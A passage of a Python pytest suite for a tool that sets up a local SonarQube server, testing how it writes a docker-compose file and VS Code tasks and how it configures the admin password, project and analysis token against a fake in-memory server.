            mod.render_tasks(existing, scanner=False)


def compose_deps(files=None, setup=None, realpath=None, symlinks=()):
    """Stub deps for `compose`: a fake repo, the tag cache, and an in-memory file store keyed by absolute path."""
    tag, _, _ = tag_stubs(CACHE)
    repo = repo_stubs(**(setup or {"files": ["package.json"]}))
    store = dict(files or {})

    def read_text(p):
        for source in (store.get, tag["read_text"], repo["read_text"]):
            found = source(p)
            if found is not None:
                return found
        return None

    deps = mod.Deps(
        **{
            **tag,
            **repo,
            "read_text": read_text,
            "exists": lambda p: p in store,
            "realpath": realpath or (lambda p: p),
            "is_symlink": lambda p: p in symlinks,
            "write_text": lambda p, text, mode=None: store.__setitem__(p, text),
        }
    )
    deps.files = store
    return deps


class TestCompose:
    def test_writes_the_compose_file_and_tasks_for_a_detected_stack(self):
        # Arrange
        deps = compose_deps()
        # Act
        res = mod.compose(ROOT, deps=deps)
        # Assert
        assert res["path"] == COMPOSE_PATH
        assert res["services"] == ["sonarqube", "scanner"]
        assert res["server"] == "sonarqube:25.2.0.1-community"
        assert res["scanner"] == "sonarsource/sonar-scanner-cli:12.0.1.1_7.10.0"
        assert "stop" not in res
        assert (
            "sonar-scanner -Dsonar.working.directory=/tmp/.scannerwork -Dsonar.projectKey=repo"
            in (deps.files[COMPOSE_PATH])
        )
        assert res["taskLabels"] == ["sonar: start", "sonar: stop", "sonar: scan"]
        assert res["tasks"] == TASKS_PATH
        assert deps.files[TASKS_PATH].endswith("}\n")

    def test_overwrites_an_existing_file_with_force(self):
        # Arrange
        fresh = compose_deps()
        mod.compose(ROOT, deps=fresh)
        deps = compose_deps({COMPOSE_PATH: "old"})
        # Act
        res = mod.compose(ROOT, force=True, deps=deps)
        # Assert
        assert res["path"] == COMPOSE_PATH
        assert deps.files[COMPOSE_PATH] == fresh.files[COMPOSE_PATH]

    def test_writes_a_server_only_file_and_reports_the_stack_stop_for_an_unsupported_stack(self):
        # Arrange
        deps = compose_deps(setup={"files": ["App.sln"]})
        # Act
        res = mod.compose(ROOT, deps=deps)
        # Assert
        assert ".NET" in res["stop"]
        assert (res["services"], res["scanner"]) == (["sonarqube"], None)
        assert "scanner:" not in deps.files[COMPOSE_PATH]
        assert res["taskLabels"] == ["sonar: start", "sonar: stop"]

    def test_keeps_a_differing_existing_file_reports_the_diff_stops_and_writes_no_tasks(self):
        # Arrange
        deps = compose_deps({COMPOSE_PATH: "old"})
        # Act
        res = mod.compose(ROOT, deps=deps)
        # Assert
        assert res["stop"] == "compose.sonar.yaml not created by this skill"
        assert (res["existing"], res["path"]) == ("differs", COMPOSE_PATH)
        assert "-old" in res["diff"]
        assert any(line.startswith("+") and "sonarqube" in line for line in res["diff"])
        assert deps.files[COMPOSE_PATH] == "old"
        assert res["tasks"] is None
        assert TASKS_PATH not in deps.files

    def test_reports_an_existing_file_identical_to_the_render_with_an_empty_diff(self):
        # Arrange
        fresh = compose_deps()
        mod.compose(ROOT, deps=fresh)
        deps = compose_deps({COMPOSE_PATH: fresh.files[COMPOSE_PATH]})
        # Act
        res = mod.compose(ROOT, deps=deps)
        # Assert
        assert (res["existing"], res["diff"]) == ("identical", [])
        assert deps.files[COMPOSE_PATH] == fresh.files[COMPOSE_PATH]

    def test_reports_no_existing_status_when_the_file_is_absent(self):
        # Arrange
        deps = compose_deps()
        # Act
        res = mod.compose(ROOT, deps=deps)
        # Assert
        assert "existing" not in res
        assert "diff" not in res

    def test_force_replaces_a_differing_file_and_reports_no_diff(self):
        # Arrange
        fresh = compose_deps()
        mod.compose(ROOT, deps=fresh)
        deps = compose_deps({COMPOSE_PATH: "old"})
        # Act
        res = mod.compose(ROOT, force=True, deps=deps)
        # Assert
        assert "existing" not in res
        assert "diff" not in res
        assert deps.files[COMPOSE_PATH] == fresh.files[COMPOSE_PATH]

    def test_returns_the_ask_before_writing(self):
        # Arrange
        deps = compose_deps(setup={"files": ["pom.xml", "build.gradle"], "texts": {"build.gradle": SONAR_GRADLE}})
        # Act
        res = mod.compose(ROOT, deps=deps)
        # Assert
        assert res["ask"] == ["maven", "gradle"]
        assert COMPOSE_PATH not in deps.files

    def test_throws_when_a_target_resolves_outside_the_root(self):
        # Arrange
        deps = compose_deps(realpath=lambda p: "/elsewhere/.vscode" if ".vscode" in p else p)
        # Act / Assert
        with pytest.raises(RuntimeError, match="outside the repo root"):
            mod.compose(ROOT, deps=deps)
        assert COMPOSE_PATH not in deps.files

    def test_throws_on_a_symlink_target_before_writing_anything(self):
        # Arrange
        deps = compose_deps(symlinks=[COMPOSE_PATH])
        # Act / Assert
        with pytest.raises(RuntimeError, match="symlink"):
            mod.compose(ROOT, deps=deps)
        assert COMPOSE_PATH not in deps.files

    def test_writes_nothing_when_the_tasks_file_has_an_invalid_shape(self):
        # Arrange
        deps = compose_deps({TASKS_PATH: "[]"})
        # Act / Assert
        with pytest.raises(ValueError, match="JSON object"):
            mod.compose(ROOT, deps=deps)
        assert COMPOSE_PATH not in deps.files

    def test_runs_the_scanner_in_the_nested_build_directory(self):
        # Arrange
        deps = compose_deps(setup={"files": ["app/pom.xml"]})
        # Act
        mod.compose(ROOT, deps=deps)
        # Assert
        assert "cd /tmp/work/app && mvn" in deps.files[COMPOSE_PATH]

    def test_merges_plain_json_tasks_and_keeps_unrelated_ones(self):
        # Arrange
        existing = {TASKS_PATH: json.dumps({"version": "2.0.0", "tasks": [{"label": "build"}]})}
        deps = compose_deps(existing)
        # Act
        res = mod.compose(ROOT, deps=deps)
        # Assert
        assert res["tasks"] == TASKS_PATH
        assert json.loads(deps.files[TASKS_PATH])["tasks"][0]["label"] == "build"

    def test_leaves_a_jsonc_tasks_file_untouched_and_reports_tasks_stop(self):
        # Arrange
        jsonc = '{ // c\n "tasks": [] }'
        deps = compose_deps({TASKS_PATH: jsonc})
        # Act
        res = mod.compose(ROOT, deps=deps)
        # Assert
        assert res["tasksStop"] == ".vscode/tasks.json is not plain JSON"
        assert res["tasks"] is None
        assert deps.files[TASKS_PATH] == jsonc
        assert COMPOSE_PATH in deps.files

    def test_requires_a_root(self):
        # Arrange
        deps = compose_deps()
        # Act / Assert
        with pytest.raises(ValueError, match="--root is required"):
            mod.compose(None, deps=deps)

    def test_main_prints_the_compose_result_json_and_passes_force(self):
        # Arrange
        io = Sink()
        deps = dataclasses.replace(compose_deps({COMPOSE_PATH: "old"}), **io.stubs())
        # Act
        code = mod.main(["compose", "--root", ROOT, "--force"], deps)
        # Assert
        assert (code, json.loads(io.out[0])["path"]) == (0, COMPOSE_PATH)

    def test_main_usage_lists_the_compose_subcommand(self):
        # Arrange
        io = Sink()
        # Act
        mod.main([], mod.Deps(**io.stubs()))
        # Assert
        assert "compose --root <dir>" in io.err[0]


ENV_PATH = os.path.join(ROOT, ".env.sonar")
IGNORE_PATH = os.path.join(ROOT, ".gitignore")
SECRET = "squ_topsecret"
MARKER_LINE = (
    "# Written by setup-local-sonarqube. Docker Compose interpolation reads the shell or .env, not this file.\n"
)


def reply(status, body=None):
    return mod.Response(status, json.dumps(body if body is not None else {}))


class FakeServer:
    """A fake SonarQube server behind `fetch`, with in-memory files, modes, and git."""

    def __init__(self, server=None, setup=None, existing=None, ignored=False, symlinks=(), docker="127.0.0.1:9000\n"):
        self.state = {
            "status": "UP",
            "admin": "admin",
            "projects": [],
            "tokens": [],
            "failGenerate": False,
            "offline": False,
            "revokeStatus": None,
            **(server or {}),
        }
        self.files = dict(existing or {})
        self.modes = {}
        self.calls = []
        self.sleeps = []
        self.docker_calls = []
        self.docker_result = docker
        self.ignored = ignored
        self.git_error = None
        repo = repo_stubs(**(setup or {"files": ["package.json"]}))
        self.repo_git = repo["git"]
        self.repo_read = repo["read_text"]
        self.deps = mod.Deps(
            git=self.git,
            docker=self.docker,
            read_text=lambda p: self.files[p] if p in self.files else self.repo_read(p),
            write_text=self.write_text,
            realpath=lambda p: p,
            is_symlink=lambda p: p in symlinks,
            sleep=self.sleeps.append,
            random_bytes=lambda n: bytes((i * 37 + 11) % 256 for i in range(n)),
            fetch=self.fetch,
        )

    def docker(self, args, _cwd):
        self.docker_calls.append(list(args))
        if isinstance(self.docker_result, Exception):
            raise self.docker_result
        return self.docker_result

    def git(self, args, cwd):
        if args[0] == "check-ignore":
            if self.git_error:
                raise self.git_error
            if self.ignored:
                return ""
            raise mod.CommandError("not ignored", 1)
        return self.repo_git(args, cwd)

    def write_text(self, path, text, mode=None):
        self.files[path] = text
        if mode is not None:
            self.modes[path] = mode

    def fetch(self, url, method, headers, body):
        parts = urllib.parse.urlsplit(url)
        endpoint = parts.path[1:]
        form = dict(urllib.parse.parse_qsl(body or ""))
        login = b64decode(headers.get("Authorization", "").replace("Basic ", "")).decode()
        host = f"{parts.hostname}:{parts.port}"
        self.calls.append({"endpoint": endpoint, "host": host, "method": method, "form": form})
        state = self.state
        if state["offline"]:
            raise mod.NetworkError("fetch failed")
        if endpoint == "api/system/status":
            return reply(200, {"status": state["status"]})
        if endpoint == "api/authentication/validate":
            return reply(200, {"valid": login == f"admin:{state['admin']}"})
        if endpoint == "api/users/change_password":
            if form.get("previousPassword") != state["admin"]:
                return reply(400)
            state["admin"] = form["password"]
            return reply(204)
        if login != f"admin:{state['admin']}":
            return reply(401)
        if endpoint == "api/projects/search":
            key = urllib.parse.parse_qs(parts.query)["projects"][0]
            return reply(200, {"components": [{"key": key}] if key in state["projects"] else []})
        if endpoint == "api/projects/create":
            state["projects"].append(form["project"])
            return reply(200, {"project": {"key": form["project"]}})
        if endpoint == "api/user_tokens/search":
            return reply(200, {"userTokens": [{"name": n} for n in state["tokens"]]})
        if endpoint == "api/user_tokens/revoke":
            state["tokens"] = [t for t in state["tokens"] if t != form["name"]]
            return reply(state["revokeStatus"]) if state["revokeStatus"] else reply(204)
        if endpoint == "api/user_tokens/generate":
            if state["failGenerate"]:
                return reply(500, {"echo": SECRET})
            state["tokens"].append(form["name"])
            return reply(200, {"token": SECRET})
        return reply(404)


class TestConfigure:
    def test_sets_the_admin_password_creates_the_project_and_writes_a_project_token_on_a_fresh_server(self):
        # Arrange
        fake = FakeServer()
        # Act
        res = mod.configure(ROOT, fake.deps)
        # Assert
        assert (res["password"], res["project"], res["token"]) == ("set", "created", "created")
        assert (res["tokenType"], res["gitignore"], res["env"]) == ("PROJECT_ANALYSIS_TOKEN", "added", ENV_PATH)
        assert fake.modes[ENV_PATH] == 0o600
        env = fake.files[ENV_PATH]
        assert env.startswith("# Written by setup-local-sonarqube")
        assert f"SONAR_TOKEN={SECRET}\n" in env
        assert "SONAR_HOST_URL=http://localhost:9000\n" in env
        assert "SONAR_PORT" not in env
        assert fake.docker_calls[0] == ["compose", "-f", "compose.sonar.yaml", "port", "sonarqube", "9000"]
        assert fake.files[IGNORE_PATH] == ".env.sonar\n"
        generate = next(c for c in fake.calls if c["endpoint"] == "api/user_tokens/generate")
        assert generate["form"]["projectKey"] == "repo"
        assert SECRET not in json.dumps(res)

    def test_generates_a_password_that_meets_the_complexity_rule_and_keeps_it_out_of_the_result(self):
        # Arrange
        fake = FakeServer()
        # Act
        res = mod.configure(ROOT, fake.deps)
        # Assert
        password = re.search(r"SONAR_ADMIN_PASSWORD=(\S+)", fake.files[ENV_PATH]).group(1)
        assert len(password) == 24
        for pattern in ["[A-Z]", "[a-z]", "[0-9]", r"[-_.+@]"]:
            assert re.search(pattern, password)
        assert password not in json.dumps(res)
        assert fake.state["admin"] == password

    def test_reuses_the_file_password_keeps_unknown_keys_and_rotates_the_token_on_a_rerun(self):
        # Arrange
        existing = {ENV_PATH: f"{MARKER_LINE}SONAR_ADMIN_PASSWORD=Known-Pass-1234\nCUSTOM=1\nSONAR_PORT=9100\n"}
        fake = FakeServer(
            existing=existing,
            docker="0.0.0.0:9123\n",
            ignored=True,
            server={"admin": "Known-Pass-1234", "projects": ["repo"], "tokens": ["cdk-setup-local-sonarqube"]},
        )
        # Act
        res = mod.configure(ROOT, fake.deps)
        # Assert
        assert (res["password"], res["project"], res["token"], res["gitignore"]) == (
            "reused",
            "exists",
            "rotated",
            "present",
        )
        assert "CUSTOM=1\n" in fake.files[ENV_PATH]
        assert "SONAR_PORT=9100\n" in fake.files[ENV_PATH]
        assert all(c["host"] == "127.0.0.1:9123" for c in fake.calls)
        assert res["url"] == "http://localhost:9123"
        assert not any(c["endpoint"] == "api/users/change_password" for c in fake.calls)
        assert IGNORE_PATH not in fake.files

    @pytest.mark.parametrize(
        "foreign",
        [
            "# my own file\nSONAR_ADMIN_PASSWORD=Known-Pass-1234\n",
            "# my own file\n# Written by setup-local-sonarqube. Any suffix.\nSONAR_ADMIN_PASSWORD=Known-Pass-1234\n",
            "",
            "\n",
        ],
    )
    def test_stops_without_a_request_or_write_when_env_sonar_lacks_the_marker_on_its_first_line(self, foreign):
        # Arrange
        fake = FakeServer(existing={ENV_PATH: foreign})
        # Act
        res = mod.configure(ROOT, fake.deps)
        # Assert
        assert res["stop"] == ".env.sonar not created by this skill"
        assert res["env"] is None
        assert (fake.calls, fake.docker_calls) == ([], [])
        assert fake.files[ENV_PATH] == foreign

    def test_does_not_stop_on_the_file_it_wrote_itself_on_a_second_run(self):
        # Arrange
        fake = FakeServer()
        mod.configure(ROOT, fake.deps)
        # Act
        second = mod.configure(ROOT, fake.deps)
        # Assert
        assert "stop" not in second
        assert second["password"] == "reused"

    def test_treats_a_marker_line_with_a_suffix_as_skill_written(self):
        # Arrange
        fake = FakeServer(existing={ENV_PATH: "# Written by setup-local-sonarqube. Any suffix.\n"})
        # Act
        res = mod.configure(ROOT, fake.deps)
        # Assert
        assert "stop" not in res
        assert res["token"] == "created"

    def test_writes_a_global_token_for_a_server_only_repo_and_appends_to_an_existing_gitignore(self):
        # Arrange
        fake = FakeServer(setup={"files": ["App.sln"]}, existing={IGNORE_PATH: "node_modules"})
        # Act
        res = mod.configure(ROOT, fake.deps)
        # Assert
        assert (res["project"], res["tokenType"]) == (None, "GLOBAL_ANALYSIS_TOKEN")
        assert not any(c["endpoint"].startswith("api/projects") for c in fake.calls)
        assert fake.files[IGNORE_PATH] == "node_modules\n.env.sonar\n"

    def test_waits_through_a_starting_server_before_it_configures(self):
        # Arrange
        fake = FakeServer(server={"status": "STARTING"}, docker="[::]:9050\n")
        original = fake.deps.fetch
        polls = []

        def fetch(url, method, headers, body):
            if url.endswith("api/system/status"):
                polls.append(url)
                if len(polls) == 3:
                    fake.state["status"] = "UP"
            return original(url, method, headers, body)

        deps = dataclasses.replace(fake.deps, fetch=fetch)
        # Act
        res = mod.configure(ROOT, deps)
        # Assert
        assert res["token"] == "created"
        assert fake.sleeps == [5, 5]
        assert res["url"] == "http://localhost:9050"

    def test_stops_when_admin_admin_is_rejected_and_no_password_file_exists(self):
        # Arrange
        fake = FakeServer(server={"admin": "Changed-By-Hand-1"})
        # Act
        res = mod.configure(ROOT, fake.deps)
        # Assert
        assert (res["stop"], res["env"]) == ("admin password unknown", None)
        assert ENV_PATH not in fake.files
        assert not any(c["endpoint"] == "api/user_tokens/generate" for c in fake.calls)

    def test_stops_when_the_server_never_reports_up(self):
        # Arrange
        fake = FakeServer(server={"status": "STARTING"})
        # Act
        res = mod.configure(ROOT, fake.deps)
        # Assert
        assert res["stop"] == "server not UP (STARTING)"
        assert len(fake.sleeps) == 29
        assert ENV_PATH not in fake.files

    def test_stops_with_unreachable_when_the_connection_fails(self):
        # Arrange
        fake = FakeServer(server={"offline": True})
        # Act
        res = mod.configure(ROOT, fake.deps)
        # Assert
        assert res["stop"] == "server not UP (unreachable)"

    def test_throws_without_the_response_body_when_token_generation_fails(self):
        # Arrange
        fake = FakeServer(server={"failGenerate": True})
        # Act / Assert
        with pytest.raises(RuntimeError, match=r"^api/user_tokens/generate failed \(500\)$"):
            mod.configure(ROOT, fake.deps)
        assert "SONAR_TOKEN" not in fake.files[ENV_PATH]

    def test_tolerates_a_404_on_revoke(self):
        # Arrange
        fake = FakeServer(server={"revokeStatus": 404})
        # Act
        res = mod.configure(ROOT, fake.deps)
        # Assert
        assert res["token"] == "created"

    def test_throws_on_any_other_revoke_failure(self):
        # Arrange
        fake = FakeServer(server={"revokeStatus": 500})
        # Act / Assert
        with pytest.raises(RuntimeError, match=r"api/user_tokens/revoke failed \(500\)"):
            mod.configure(ROOT, fake.deps)

    def test_keeps_the_new_admin_password_on_disk_and_ignored_when_a_later_call_fails(self):
        # Arrange
        fake = FakeServer(server={"failGenerate": True})
        # Act / Assert
        with pytest.raises(RuntimeError, match="generate failed"):
            mod.configure(ROOT, fake.deps)
        password = re.search(r"SONAR_ADMIN_PASSWORD=(\S+)", fake.files[ENV_PATH]).group(1)
        assert fake.state["admin"] == password
        assert fake.modes[ENV_PATH] == 0o600
        assert fake.files[IGNORE_PATH] == ".env.sonar\n"

    def test_writes_nothing_when_the_ignore_check_itself_fails(self):
        # Arrange
        fake = FakeServer()
        fake.git_error = mod.CommandError("boom", 128)
        # Act / Assert
        with pytest.raises(mod.CommandError, match="boom"):
            mod.configure(ROOT, fake.deps)
        assert ENV_PATH not in fake.files

    def test_throws_when_env_sonar_is_a_symlink(self):
        # Arrange
        fake = FakeServer(symlinks=[ENV_PATH])
        # Act / Assert
        with pytest.raises(RuntimeError, match="symlink or resolves outside"):
            mod.configure(ROOT, fake.deps)
        assert fake.calls == []

    def test_rejects_a_missing_root(self):
        # Arrange
        fake = FakeServer()
        # Act / Assert
        with pytest.raises(ValueError, match="--root is required"):
            mod.configure(None, fake.deps)
        assert fake.calls == []

    def test_rejects_when_docker_cannot_report_the_port(self):
        # Arrange
        fake = FakeServer(docker=RuntimeError("no such service"))
        # Act / Assert
        with pytest.raises(RuntimeError, match="no such service"):
            mod.configure(ROOT, fake.deps)
        assert fake.calls == []

    @pytest.mark.parametrize("docker", ["", "foo", "127.0.0.1:0", "127.0.0.1:70000"])
    def test_rejects_unparseable_or_out_of_range_published_ports(self, docker):
        # Arrange
        fake = FakeServer(docker=docker)
        # Act / Assert
        with pytest.raises(RuntimeError, match="sonarqube port not published"):
            mod.configure(ROOT, fake.deps)

    @pytest.mark.parametrize(
        ("stack", "project", "token_type"),
        [("maven", "created", "PROJECT_ANALYSIS_TOKEN"), ("gradle", None, "GLOBAL_ANALYSIS_TOKEN")],
    )
    def test_main_passes_the_chosen_stack_to_detect_in_an_ambiguous_repo(self, stack, project, token_type):
        # Arrange
        io = Sink()
        # The gradle build does not apply org.sonarqube, so only the maven choice yields a project.
        fake = FakeServer(setup={"files": ["pom.xml", "build.gradle"]})
        deps = dataclasses.replace(fake.deps, **io.stubs())
        # Act
        code = mod.main(["configure", "--root", ROOT, "--stack", stack], deps)
        # Assert
        res = json.loads(io.out[0])
        assert (code, res["project"], res["tokenType"]) == (0, project, token_type)

    def test_rejects_a_stack_other_than_maven_or_gradle(self):
        # Arrange
        fake = FakeServer()
        # Act / Assert
        with pytest.raises(ValueError, match="--stack must be maven or gradle"):
            mod.configure(ROOT, fake.deps, stack="cli")
        assert fake.calls == []

    def test_takes_the_stack_by_keyword(self):
        # Arrange
        fake = FakeServer(setup={"files": ["pom.xml", "build.gradle"]})
        # Act
        res = mod.configure(ROOT, fake.deps, stack="maven")
        # Assert
        assert res["project"] == "created"

    def test_rejects_a_positional_stack(self):
        # Arrange
        fake = FakeServer()
        # Act / Assert
        with pytest.raises(TypeError):
            mod.configure(ROOT, fake.deps, "maven")
        assert fake.calls == []

    def test_usage_mentions_the_configure_stack_option(self):
        # Arrange
        io = Sink()
        # Act
        mod.main([], mod.Deps(**io.stubs()))
        # Assert
        assert "configure --root <dir> [--stack <maven|gradle>]" in io.err[0]

    def test_main_passes_root_only_and_prints_the_result_json(self):
        # Arrange
        io = Sink()
        fake = FakeServer(server={"offline": True}, docker="127.0.0.1:8080\n")
        deps = dataclasses.replace(fake.deps, **io.stubs())
        # Act
        code = mod.main(["configure", "--root", ROOT], deps)
        # Assert
        assert (code, json.loads(io.out[0])["url"]) == (0, "http://localhost:8080")
        assert fake.calls[0]["host"] == "127.0.0.1:8080"

    def test_main_usage_lists_the_configure_subcommand(self):
        # Arrange
        io = Sink()
        # Act
        mod.main([], mod.Deps(**io.stubs()))
        # Assert
        assert "configure --root <dir>" in io.err[0]
